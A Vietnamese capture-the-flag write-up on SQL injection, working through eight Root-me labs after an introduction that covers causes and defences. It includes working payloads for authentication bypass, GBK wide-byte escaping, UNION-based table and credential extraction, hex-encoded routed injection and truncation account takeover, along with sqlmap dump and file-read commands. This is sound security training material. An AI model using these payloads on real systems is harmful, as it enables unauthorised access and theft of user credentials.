---
title: "Topic: SQL Injection"
date: 2026-12-17
draft: false
description: "SQLI"
tags: ["Root-me", "Pentest", "Offensive", "SQL Injection"]
---
## Giới thiệu
SQL Injection (SQLi) là lỗ hổng xảy ra khi ứng dụng ghép trực tiếp dữ liệu người dùng nhập vào câu truy vấn SQL mà không kiểm soát đúng cách. Kẻ tấn công lợi dụng điều này để chèn thêm câu lệnh SQL của riêng mình, làm thay đổi ý định ban đầu của truy vấn. Lỗ hổng này tồn tại từ rất lâu nhưng vẫn nằm trong nhóm Injection của OWASP Top 10.
![](images/image-20261217T215815.webp)

Nguyên nhân gốc rễ là ứng dụng không phân biệt được đâu là code và đâu là dữ liệu. Hãy xem một đoạn code đăng nhập ghép chuỗi như sau:
```
SELECT * FROM users WHERE username = '$user' AND password = '$pass'
```
Nếu $user nhận giá trị admin'--, phần còn lại của câu truy vấn bị biến thành comment. Điều kiện kiểm tra mật khẩu biến mất, và kẻ tấn công có thể đăng nhập mà không cần biết mật khẩu.

**Hậu quả có thể gồm**:

- Bypass xác thực
- Đọc dữ liệu nhạy cảm (tài khoản, thông tin khách hàng)
- Sửa hoặc xóa dữ liệu
- Trong một số trường hợp, chiếm quyền điều khiển máy chủ

**Các dạng thường gặp**:

- In-band (Union-based, Error-based): kết quả hiện trực tiếp trong phản hồi của ứng dụng.
- Blind (Boolean-based, Time-based): ứng dụng không trả dữ liệu trực tiếp, kẻ tấn công suy ra thông tin từ hành vi hoặc thời gian phản hồi.
- Out-of-band: dữ liệu được gửi ra ngoài qua một kênh khác như DNS hoặc HTTP.

**Cách phòng chống**:

- Dùng prepared statement / parameterized query (biện pháp quan trọng nhất), để dữ liệu luôn được xử lý như giá trị chứ không phải câu lệnh.
- Validate đầu vào theo whitelist và dùng ORM đúng cách.
- Áp dụng nguyên tắc đặc quyền tối thiểu cho tài khoản database.
- Không hiển thị thông báo lỗi chi tiết cho người dùng.
- Dùng WAF như một lớp bảo vệ bổ sung, nhưng không thay thế được việc sửa code.

## LAB 01: SQL Injection: Authentication
Link Lab: http://challenge01.root-me.org/web-serveur/ch9/

Truy cập vào url trên ta được form đăng nhập
![](images/image-20261217T220649.webp)

Thử login với username:admin và pass: admin123, sau đó dùng burpsuite bắt lại request
![](images/image-20261217T220759.webp)
Chuyển request này qua repeater để chỉnh sửa (chuột phải => send to repeater)
Thử chèn một kí tự nháy đằng sau tên đăng nhập và quan sát phản hồi
![](images/image-20261217T221058.webp)
Ngay lập tức server trả về lỗi cho thấy đây là DB SQlite3, thông báo có một ký tự được xử lý không đúng. Để bypass đăng nhập, thử dùng cú pháp comment để vô hiệu hóa phần còn lại của câu truy vấn.
```
login=admin'--&password=admin123
```
![](images/image-20261217T221254.webp)
Chúng ta đã vào được trang quản trị admin.
Nguyên nhân ở đây là dev đã xây dựng câu truy vấn SQL bằng cách ghép chuỗi trực tiếp dữ liệu người dùng nhập vào, thay vì dùng prepared statement. Câu truy vấn phía backend có dạng gần như:
```
SELECT * FROM users WHERE username = '$login' AND password = '$password'
```
Lỗi gốc nằm ở chỗ: server coi $login và $password là một phần của code SQL, trong khi đáng lẽ chúng chỉ nên là dữ liệu. Không có lớp nào đứng giữa để đảm bảo input của bạn chỉ được hiểu là một chuỗi ký tự thuần túy. 
Khi dùng payload admin'-- thì thực tế câu truy vấn chỉ còn 
```
SELECT * FROM users WHERE username = 'admin'--' AND password = 'admin123'
```
Phần sau -- là comment nên hoàn toàn k được thực thi dẫn tới câu truy vấn chỉ còn kiểm tra xem có người dùng admin hay không, nếu có sẽ đăng nhập dược vào trang quản trị.

Sau khi login được vào trang quản trị, inspect form đăng nhập thì xuất hiện pass admin: ![](images/image-20261217T222106.webp)

## Lab 02: SQL injection - Authentication - GBK
Truy cập link lab: http://challenge01.root-me.org/web-serveur/ch42/
![](images/image-20261217T222512.webp)
Vẫn là form đăng nhập tương tự bài trước, lần này thử lại payload cũ xem có bypass được không
![](images/image-20261217T222633.webp)
Lần này payload cũ đã không thực thi được trong bài này do bị lọc bởi cơ chế bảo mật. Tên lab gợi ý đây là GBK, lỗ hổng GBK wide-byte injection, một kỹ thuật bypass khi ứng dụng dùng addslashes() hoặc tương tự để escape dấu nháy, nhưng database lại chạy ở charset GBK.

Bài này thường mô phỏng tình huống server có escape dấu ' (biến nó thành \') để chặn SQLi cơ bản. Câu hỏi là: làm sao bypass được khi dấu nháy của bạn đã bị "vô hiệu hóa" bằng dấu \ phía trước?

**Lý thuyết cơ chế GBK**: 
GBK là bộ mã hai byte (double-byte) cho tiếng Trung. Một số byte cao (0x80–0xFF) đứng trước một ký tự khác có thể bị trình xử lý charset GBK gộp thành một ký tự Trung Quốc duy nhất. Ký tự \ trong ASCII có mã byte là 0x5C.
![](images/image-20261217T223948.webp)
Sử dụng payload sau để bypass cơ chế xác thực
```
%BF%27 OR 1=1%23
```
![](images/image-20261217T224304.webp)![](images/image-20261217T224315.webp)

## Lab 03: SQL Injection - String
Truy cập link lab: http://challenge01.root-me.org/web-serveur/ch19/

![](images/image-20261219T154944.webp)
Lần này lỗ hổng không ở form đăng nhập mà lại nằm ở chức năng search.
![](images/image-20261219T155757.webp)
Tiếp theo cần xác định xem có bao nhiêu cột được trả về bằng payload order by
```
recherche=ronaldo' order by 3--
```
Lỗi trả về cho thấy số cột không thể lớn hơn 3
![](images/image-20261219T160329.webp)
Tiếp tục thử với số cột là 2 và lần này đã k gặp lỗi => số lượng cột trong bảng là 2.
![](images/image-20261219T160902.webp)
Test xem cột nào có thể hiển thị dữ liệu bằng union select
![](images/image-20261219T161354.webp)
Cả hai cột đều có thể hiển thị dữ liệu, vì đây là SQLite3 nên ta có thể liệt kê các bảng bằng sqlite_master.
```
recherche=ronaldo' union select 'a', name from sqlite_master WHERE type='table'--
```
![](images/image-20261219T161626.webp)
Ta đã xác định được 2 bảng là users và news, để lấy được pass của admin, cần tập trung vào bảng users.

SQlite lưu câu lệnh tạo bảng trong cột sql của sqlite master, dùng payload sau để xem cấu trúc bảng.
```
ronaldo' UNION SELECT sql,'test' FROM sqlite_master WHERE name='users'-- 
```
![](images/image-20261219T161958.webp)
Cuối cùng lấy username và password trong bảng users.
![](images/image-20261219T162111.webp)

## LAB 04: SQL injection - Numeric
Tên lab gợi ý đây là sqli ở đầu vào là số, thử thêm dấu nháy ' vào sau news_id
![](images/image-20261219T162559.webp)
Tiếp tục dùng order by để test số lượng cột, bài này trả về 3 cột.
![](images/image-20261219T162914.webp)
Kiểm tra xem cột nào trả về dữ liệu
![](images/image-20261219T163339.webp)
Cột 2 và 3 trả về dữ liệu, tiếp theo ta sẽ liệt kê các bảng.
![](images/image-20261219T164107.webp)
char(116,97,98,108,101) là hàm trong SQLite3 dùng để chuyển các mã số Unicode thành ký tự, sau đó ghép chúng thành một chuỗi, ở đây là chuỗi table.

Cuối cùng là lấy username và password
![](images/image-20261219T164308.webp)

## LAB 05: SQL Injection Routed
Thêm nháy vào ô tìm kiếm sẽ được lỗi
![](images/image-20261219T171632.webp)
Thử union select và xem kết quả trả về
![](images/image-20261219T172028.webp)
Ở đây không trả về lỗi gì mà còn trả về id và email của user. Đây là dạng sql route khi câu truy vấn 1 lấy dữ liệu ta nhập vào thể thực hiện truy vấn thứ 2.

Giả sử ứng dụng có hai truy vấn:
```
-- Query 1: Tìm ID
SELECT id FROM users WHERE login='$login';

-- Query 2: Tìm email theo ID
SELECT email FROM users WHERE id=$id;
```
Tiếp theo ta cần kiểm thử xem Query 2 có thực thi từ query 1 không ,thử payload sau:
```
1 AND 1=2
```
![](images/image-20261219T175409.webp)
Lab đã có bộ lọc và phát hiện ra attack, thử chuyển sang dạng hex.
![](images/image-20261219T175449.webp)
Ở đây dù 1=2 là sai nhưng phản hồi vẫn trả về email, điều đó cho thấy tham số ta chèn vào đang nằm trong ''. Câu truy vấn dạng có thể như sau:
```
SELECT email FROM users WHERE id='1 AND 1=2';
```
Mysql tự đổi payload chúng ta thành 1 và so sánh với câu truy vấn trong code dẫn tới id ở đây là 1 và vẫn trả về email. Để bypass, ta phải chèn ' vào sau số 1 để thoát ra khỏi nháy kép.
![](images/image-20261219T175825.webp)
Vì 1=2 sai nên ở đây không có email nào đc trả về.

Thử payload đúng 1' and 1=1-- - để kiểm tra xem có trả về email của user có id=1 không và phải chuyển sang dạng hex.

![](images/image-20261219T180006.webp)
Email của user có id=1 đã xuất hiện.
Đến đây ta cần tạo một chuỗi union select để query 1 chuyển tiếp và query 2 thực thi, ví dụ như sau
```
1' UNION SELECT 'TEST'-- -
```
Nếu Query 2 chỉ SELECT một cột email, câu truy vấn có thể trở thành:
```
SELECT email FROM users WHERE id='1'
UNION SELECT 'TEST'-- -';
```
Nếu response xuất hiện test => có thể ghép dữ liệu tùy ý vào kết quả query 2.

Để tránh kết quả id 1 che mất dòng TEST, ta dùng 1 id không tồn tại trong hệ thống
```
0x393939392720554E494F4E2053454C454354202754455354272D2D202D
```
![](images/image-20261219T223354.webp)
Phản hồi cho thấy lỗi số lượng cột, cần xác định số lượng cột của query 2.

Thử tăng số lượng cột lên 2 sẽ không gặp lỗi nữa => Số lượng cột của query 2 là 2.
```
ronaldo' UNION SELECT 0x393939392720554E494F4E2053454C45435420312C322D2D202D-- -
```
![](images/image-20261219T223709.webp)

Ta sẽ xác định xem cột nào có thể khai thác
```
ronaldo' UNION SELECT 0x393939392720554E494F4E2053454C454354203131312C3232322D2D202D-- -
```
![](images/image-20261219T225500.webp)
Cột thứ nhất là id nên chỉ trả về số, cột 2 trả về email nên có thể trả về dạng chuỗi, chúng ta lợi dụng cột này để tìm phiên bản database.
![](images/image-20261219T232914.webp)
Response đã trả về phiên bản của mysql, bước tiếp theo là lấy database
```
9999' UNION SELECT 111,database()-- -
```
![](images/image-20261219T233333.webp)
Liệt kê các bảng trong database
```
9999' UNION SELECT 111,GROUP_CONCAT(table_name)
FROM information_schema.tables
WHERE table_schema=database()-- -
```
![](images/image-20261219T233721.webp)

Tiếp theo là liệt kê các cột trong bảng users.
```
9999' UNION SELECT 111,GROUP_CONCAT(column_name)
FROM information_schema.columns
WHERE table_schema=database()
AND table_name='users'-- -
```
![](images/image-20261219T234059.webp)
Cuối cùng là lấy login, password từ bảng users
```
9999' UNION SELECT 111,GROUP_CONCAT(CONCAT(login,0x3a,password)) FROM users-- -
```
![](images/image-20261219T235546.webp)

## Lab 06: SQL Truncation

Truy cập vào url web ta thấy được chức năng đăng ký tài khoản.
![](images/image-20261220T172633.webp)
Thử đăng kí một tài khoản admin và bắt lại request bằng burpsuite.
![](images/image-20261220T172904.webp)
Đoạn comment trong phản hồi đã tiết lộ cấu trúc database mà ta có thể khai thác, login VARCHAR(12) nghĩa là username được lưu tối đa 12 ký tự.

Bước tiếp theo chúng ta cần xây dựng payload sql injection truncation, giả sử chúng ta muốn tạo tài khoản có username bị cắt thành admin cộng các dấu cách.

Cột login chỉ chứa tối đa 12 ký tự, nên ta xây dựng:
![](images/image-20261220T173203.webp)
Trong một số cấu hình MySQL, admin và admin         có thể được coi là bằng nhau khi so sánh chuỗi.

Sử dụng payload sau trong burp để kiểm thử 
```
login=admin%20%20%20%20%20%20%20X&password=Test12345
```
Trong đó:
- admin: Tên tài khoản chúng ta muốn kiểm tra.
- %20 lặp 7 lần: 7 dấu cách.
- X: Ký tự thứ 13, dự kiến bị cắt.
- Test12345: Mật khẩu 9 ký tự, đáp ứng yêu cầu tối thiểu.
![](images/image-20261220T173435.webp)
Cuối cùng là đăng nhập với tài khoản admin mà ta vừa tạo
![](images/image-20261220T173519.webp)

## Lab 07: SQL Injection: Error
Link: http://challenge01.root-me.org/web-serveur/ch34/

Bài này lỗi nằm ở page Content, thử thêm dấu ' sẽ xuất hiện lỗi.
![](images/image-20261220T174518.webp)

Copy request trong burp lưu vào file txt và chuyển vào sqlmap để khai thác tự động
![](images/image-20261220T222235.webp)
```
sqlmap -r request -p order --dbs --batch
```
Sau một lúc sqlmap chạy tự động sẽ thu được 3 DB lộ ra, nhưng để khai thác lab này ta chỉ cần tập trung vào database public.
![](images/image-20261220T222353.webp)
Tiếp tục dùng payload sau để lấy được các bảng trong DB public
```
sqlmap -r request -D public --tables
```
Kết quả SQLmap trả về
```
Parameter: order (GET)
    Type: boolean-based blind
    Title: PostgreSQL boolean-based blind - ORDER BY, GROUP BY clause
    Payload: action=contents&order=ASC,(SELECT (CASE WHEN (1162=1162) THEN 1 ELSE 1/(SELECT 0) END))

    Type: error-based
    Title: PostgreSQL error-based - ORDER BY, GROUP BY clause
    Payload: action=contents&order=ASC,(CAST((CHR(113)||CHR(122)||CHR(120)||CHR(98)||CHR(113))||(SELECT (CASE WHEN (8079=8079) THEN 1 ELSE 0 END))::text||(CHR(113)||CHR(98)||CHR(113)||CHR(112)||CHR(113)) AS NUMERIC))
---
[06:25:40] [INFO] the back-end DBMS is PostgreSQL
web application technology: Nginx
back-end DBMS: PostgreSQL
[06:25:40] [INFO] fetching tables for database: 'public'
[06:25:40] [WARNING] reflective value(s) found and filtering out
[06:25:41] [INFO] retrieved: 'm3mbr35t4bl3'
[06:25:41] [INFO] retrieved: 'contents'
Database: public
[2 tables]
+--------------+
| contents     |
| m3mbr35t4bl3 |
+--------------+

```
Cuối cùng tiến hành dump toàn bộ bảng trên
```
sqlmap -r request -D public -T m3mbr35t4bl3 --dump
```

![](images/image-20261220T223216.webp)

## Lab 08: SQL injection - File reading
Bài này lỗi ở tham số id
![](images/image-20261220T224337.webp)
Tiếp tục dùng SQLmap để khai thác lấy DB
```
sqlmap -r request -p id --dbs --batch
```
Kết quả trả về
```
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: action=members&id=1 AND 3085=3085

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: action=members&id=1 AND EXTRACTVALUE(9903,CONCAT(0x5c,0x7171717171,(SELECT (ELT(9903=9903,1))),0x7171627071))

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: action=members&id=1 AND (SELECT 1405 FROM (SELECT(SLEEP(5)))Wmgb)

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: action=members&id=-9725 UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x7171717171,0x5a49767878794d6149554c504b525549654249647973636a4b726d56555743766548446162646e67,0x7171627071)-- -
---
[06:41:52] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.1 (MariaDB fork)
[06:41:52] [INFO] fetching database names
[06:41:52] [WARNING] potential permission problems detected ('command denied')
[06:41:52] [INFO] retrieved: 'information_schema'
[06:41:53] [INFO] retrieved: 'test'
[06:41:53] [INFO] retrieved: 'c_webserveur_31'
available databases [3]:                                                                                                                                                                     
[*] c_webserveur_31
[*] information_schema
[*] test
```
Lấy các bảng trong DB c_webserveur_31
```
sqlmap -r request -D  c_webserveur_31 --tables
```

Kết quả trả về
```
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: action=members&id=1 AND 3085=3085

    Type: error-based
    Title: MySQL >= 5.1 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (EXTRACTVALUE)
    Payload: action=members&id=1 AND EXTRACTVALUE(9903,CONCAT(0x5c,0x7171717171,(SELECT (ELT(9903=9903,1))),0x7171627071))

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: action=members&id=1 AND (SELECT 1405 FROM (SELECT(SLEEP(5)))Wmgb)

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: action=members&id=-9725 UNION ALL SELECT NULL,NULL,NULL,CONCAT(0x7171717171,0x5a49767878794d6149554c504b525549654249647973636a4b726d56555743766548446162646e67,0x7171627071)-- -
---
[06:45:55] [INFO] the back-end DBMS is MySQL
web application technology: Nginx
back-end DBMS: MySQL >= 5.1 (MariaDB fork)
[06:45:55] [INFO] fetching tables for database: 'c_webserveur_31'
[06:45:56] [WARNING] potential permission problems detected ('command denied')
[06:45:56] [WARNING] reflective value(s) found and filtering out
Database: c_webserveur_31
[1 table]
+--------+
| member |
+--------+

```
Dump dữ liệu bảng
```
sqlmap -r request -D c_webserveur_31 -T member --dump
```
Cuối cùng lấy được password của admin
![](images/image-20261220T224914.webp)

Tuy nhiên đây không phải password dạng plain text mà là dạng b64 ,tuy nhiên dùng decode b64 ra thì sẽ không hiển thị pass. Từ tên lab là file reading => ta phải đọc được source code của lab.
```
sqlmap -r request -T id --file-read=/challenge/web-serveur/ch31/index.php
```
Sau khi trích xuất được file PHP, đưa vào AI phân tích thì chức năng của nó như sau
![](images/image-20261220T231412.webp)
Chạy đoạn mã python sau để giải mã base64, sau đó XOR với khóa lấy từ mã nguồn PHP để khôi phục SHA-1 hash của mật khẩu admin.
```
import base64

key = "c92fcd618967933ac463feb85ba00d5a7ae52842"
cipher = "VA5QA1cCVQgPXwEAXwZVVVsHBgtfUVBaV1QEAwIFVAJWAwBRC1tRVA=="

decoded = base64.b64decode(cipher)
hash_value = bytes(
    a ^ b for a, b in zip(key.encode(), decoded)
)

print(hash_value.decode())
```
Kêt quả thu được là : 77be4fc97f77f5f48308942bb6e32aacabed9cef

Tiếp theo tiến hành decrypt SHA-1 trên trang hashes.com
![](images/image-20261220T232350.webp)